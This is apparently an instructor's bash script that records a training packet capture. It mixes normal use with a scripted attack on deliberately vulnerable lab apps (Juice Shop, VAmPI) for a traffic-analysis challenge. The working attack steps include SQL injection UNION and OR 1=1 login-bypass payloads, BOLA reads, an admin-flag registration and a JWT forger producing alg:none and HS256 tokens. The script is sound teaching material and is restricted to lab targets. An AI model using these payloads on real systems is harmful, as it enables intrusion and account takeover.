#!/usr/bin/env bash
# INSTRUCTOR ONLY. Record the challenge 4 capture: normal use mixed with a short,
# low-volume attack, against your own lab target. About 40 requests over a few
# minutes. No guessing, no flooding.
#
# Run on your own attacker VM:   ./generate-capture.sh
# Output: capture.pcapng and capture-truth.tsv in the current directory.
#
# It resets VAmPI (/createdb) before recording.
set -euo pipefail

TARGET="${TARGET:-10.20.1.20}"
JUICE="http://${TARGET}:${JUICE_PORT:-3000}"
VAMPI="http://${TARGET}:${VAMPI_PORT:-5000}"
OUT="${OUT:-capture.pcapng}"
TRUTH="${TRUTH:-capture-truth.tsv}"
PAUSE="${PAUSE:-3}" # seconds between requests

case "$TARGET" in
  10.20.1.20)
    IFACE="${IFACE:-$(ip -4 route show default | awk '{print $5; exit}')}"
    NORMAL_SRC="10.20.1.10"
    ATTACK_SRC="10.20.1.11"
    ;;
  127.0.0.1) # local rehearsal against containers on this machine
    IFACE="${IFACE:-lo0}"
    NORMAL_SRC="127.0.0.1"
    ATTACK_SRC="127.0.0.1"
    ;;
  *)
    echo "Refusing: TARGET must be the lab target or 127.0.0.1." >&2
    exit 1
    ;;
esac

NORMAL_UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15"
ATTACK_UA="Mozilla/5.0 (X11; Linux x86_64) sysaudit/0.9"

for tool in curl jq python3 dumpcap; do
  command -v "$tool" >/dev/null || { echo "missing tool: $tool" >&2; exit 1; }
done

# call SOURCE AGENT METHOD URL [JSON_BODY] [TOKEN]  -> sets BODY and CODE
call() {
  local src="$1" ua="$2" method="$3" url="$4" data="${5:-}" token="${6:-}"
  local args=(-sS -g --max-time 20 --interface "$src" -A "$ua" -X "$method" -w '\n%{http_code}')
  [ -n "$data" ] && args+=(-H 'Content-Type: application/json' --data "$data")
  [ -n "$token" ] && args+=(-H "Authorization: Bearer $token")
  local response curl_rc
  for _attempt in 1 2 3; do
    # The assignment runs as an `if` condition so `set -e` does not abort
    # the script on a non-zero curl exit before curl_rc can be inspected.
    if response="$(curl "${args[@]}" "$url")"; then
      curl_rc=0
    else
      curl_rc=$?
    fi
    # Juice Shop's /ftp directory listing sends a Content-Length 12 bytes
    # larger than the body it actually writes — reproducible every time,
    # even with a bare curl, and the body curl did receive is complete.
    # Accept curl's exit 18 (partial transfer) rather than retry a server
    # bug that will never clear up; any other non-zero exit is a real,
    # possibly transient, network failure worth retrying.
    if [ "$curl_rc" -eq 0 ] || [ "$curl_rc" -eq 18 ]; then
      CODE="${response##*$'\n'}"
      BODY="${response%$'\n'*}"
      return 0
    fi
    sleep 1
  done
  echo "curl failed 3 times for $method $url (exit $curl_rc)" >&2
  return 1
}

# step ACTOR LABEL EXPECTED_CODE METHOD URL [JSON_BODY] [TOKEN]
step() {
  local actor="$1" label="$2" expect="$3"
  shift 3
  sleep "$PAUSE"
  local when
  when="$(date -u +%H:%M:%S)"
  if [ "$actor" = attack ]; then
    call "$ATTACK_SRC" "$ATTACK_UA" "$@"
  else
    call "$NORMAL_SRC" "$NORMAL_UA" "$@"
  fi
  printf '%s\t%s\t%s\t%s\t%s\t%s\n' "$when" "$actor" "$CODE" "$1" "$2" "$label" >>"$TRUTH"
  if [ "$CODE" != "$expect" ]; then
    echo "step '$label' returned $CODE, expected $expect: ${BODY:0:300}" >&2
    exit 1
  fi
}

urlencode() { python3 -c 'import sys,urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$1"; }
user_json() { jq -cn --arg u "$1" --arg p "$2" --arg e "$3" '{username:$u,password:$p,email:$e}'; }
juice_login_json() { jq -cn --arg e "$1" --arg p "$2" '{email:$e,password:$p}'; }

# ---- Preparation (not captured) ---------------------------------------------
# Invented accounts that exist only inside these throwaway applications.
run_id="$(date +%s)"
MARIA_MAIL="maria.${run_id}@shop.test"
INTRUDER_MAIL="k.novak.${run_id}@mail.test"

prep() {
  call "$NORMAL_SRC" "$NORMAL_UA" "$@"
  case "$CODE" in 2*) ;; *) echo "preparation failed ($CODE) at $2: ${BODY:0:300}" >&2; exit 1 ;; esac
}

prep GET "$VAMPI/createdb"
prep POST "$VAMPI/users/v1/register" "$(user_json maria sunflower-test-1 maria@shop.test)"
prep POST "$VAMPI/users/v1/register" "$(user_json temp_intern intern-test-1 intern@shop.test)"
prep POST "$JUICE/api/Users" "$(jq -cn --arg e "$MARIA_MAIL" '{email:$e,password:"sunflower-test-1",passwordRepeat:"sunflower-test-1"}')"

: >"$TRUTH"
rm -f "$OUT"

# ---- Capture ----------------------------------------------------------------
dumpcap -q -i "$IFACE" \
  -f "host ${TARGET} and (tcp port ${JUICE_PORT:-3000} or tcp port ${VAMPI_PORT:-5000})" \
  -w "$OUT" &
capture_pid=$!
trap 'kill -INT "$capture_pid" 2>/dev/null || true' EXIT
sleep 3
kill -0 "$capture_pid" 2>/dev/null || { echo "dumpcap did not start" >&2; exit 1; }

# Normal use
step normal "shop front page" 200 GET "$JUICE/"
step normal "product search" 200 GET "$JUICE/rest/products/search?q=apple"
step normal "mistyped password (benign)" 200 POST "$VAMPI/users/v1/login" '{"username":"maria","password":"sunflower-test-l"}'
step normal "correct password" 200 POST "$VAMPI/users/v1/login" '{"username":"maria","password":"sunflower-test-1"}'
maria_vampi="$(jq -er .auth_token <<<"$BODY")"
step normal "add own book" 200 POST "$VAMPI/books/v1" '{"book_title":"maria_diary","secret":"spare key is under the third pot"}' "$maria_vampi"
step normal "shop login" 200 POST "$JUICE/rest/user/login" "$(juice_login_json "$MARIA_MAIL" sunflower-test-1)"
maria_juice="$(jq -er .authentication.token <<<"$BODY")"
maria_basket="$(jq -er .authentication.bid <<<"$BODY")"
step normal "add to own basket" 200 POST "$JUICE/api/BasketItems" "{\"ProductId\":1,\"BasketId\":\"${maria_basket}\",\"quantity\":1}" "$maria_juice"

# Attack: reconnaissance
step attack "recon robots.txt" 200 GET "$JUICE/robots.txt"
step attack "recon ftp listing" 200 GET "$JUICE/ftp"
step attack "recon metrics" 200 GET "$JUICE/metrics"
step normal "product search" 200 GET "$JUICE/rest/products/search?q=banana"
step attack "recon API docs" 200 GET "$VAMPI/openapi.json"
step attack "debug endpoint leaks passwords" 200 GET "$VAMPI/users/v1/_debug"

# Attack: injection against the shop
step attack "quote probe causes error" 500 GET "$JUICE/rest/products/search?q=$(urlencode "apple'")"
step attack "wrong column count" 500 GET "$JUICE/rest/products/search?q=$(urlencode "zz%')) UNION SELECT 1,2,3-- ")"
step attack "schema read by UNION" 200 GET "$JUICE/rest/products/search?q=$(urlencode "zz%')) UNION SELECT sql,2,3,4,5,6,7,8,9,10 FROM sqlite_master-- ")"
step normal "view own basket" 200 GET "$JUICE/rest/basket/${maria_basket}" "" "$maria_juice"
step attack "login bypass as admin" 200 POST "$JUICE/rest/user/login" "$(juice_login_json "' OR 1=1-- " x)"

# Attack: access control
step attack "register own shop account" 201 POST "$JUICE/api/Users" "$(jq -cn --arg e "$INTRUDER_MAIL" '{email:$e,password:"intruder-test-1",passwordRepeat:"intruder-test-1"}')"
step attack "login own shop account" 200 POST "$JUICE/rest/user/login" "$(juice_login_json "$INTRUDER_MAIL" intruder-test-1)"
intruder_juice="$(jq -er .authentication.token <<<"$BODY")"
step attack "read another user's basket" 200 GET "$JUICE/rest/basket/${maria_basket}" "" "$intruder_juice"

# Attack: API
step attack "login with leaked password" 200 POST "$VAMPI/users/v1/login" '{"username":"name1","password":"pass1"}'
name1="$(jq -er .auth_token <<<"$BODY")"
step attack "delete as ordinary user refused" 401 DELETE "$VAMPI/users/v1/temp_intern" "" "$name1"
step attack "register with admin flag" 200 POST "$VAMPI/users/v1/register" '{"username":"svc_backup","password":"backup-test-1","email":"backup@mail.test","admin":true}'
step attack "login new admin" 200 POST "$VAMPI/users/v1/login" '{"username":"svc_backup","password":"backup-test-1"}'
admin_token="$(jq -er .auth_token <<<"$BODY")"
step normal "list books" 200 GET "$VAMPI/books/v1" "" "$maria_vampi"
step attack "list books" 200 GET "$VAMPI/books/v1" "" "$admin_token"
step attack "read another user's secret (BOLA)" 200 GET "$VAMPI/books/v1/maria_diary" "" "$admin_token"

# Tokens: an unsigned one (refused) and one signed with the key from the source.
forged="$(python3 - "$admin_token" <<'PY'
import base64, hashlib, hmac, json, sys

def enc(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

payload = sys.argv[1].split(".")[1]
claims = json.loads(base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))
claims["sub"] = "maria"
body = enc(json.dumps(claims).encode())
print(enc(b'{"alg":"none","typ":"JWT"}') + "." + body + ".")
signed = enc(b'{"alg":"HS256","typ":"JWT"}') + "." + body
print(signed + "." + enc(hmac.new(b"random", signed.encode(), hashlib.sha256).digest()))
PY
)"
step attack "unsigned token refused" 401 GET "$VAMPI/me" "" "$(sed -n 1p <<<"$forged")"
step attack "forged token accepted as maria" 200 GET "$VAMPI/me" "" "$(sed -n 2p <<<"$forged")"
step attack "delete user as new admin" 200 DELETE "$VAMPI/users/v1/temp_intern" "" "$admin_token"
step normal "shop front page" 200 GET "$JUICE/"

sleep 3
kill -INT "$capture_pid"
wait "$capture_pid" || true
trap - EXIT

echo "Wrote $OUT and $TRUTH ($(wc -l <"$TRUTH" | tr -d ' ') requests)."
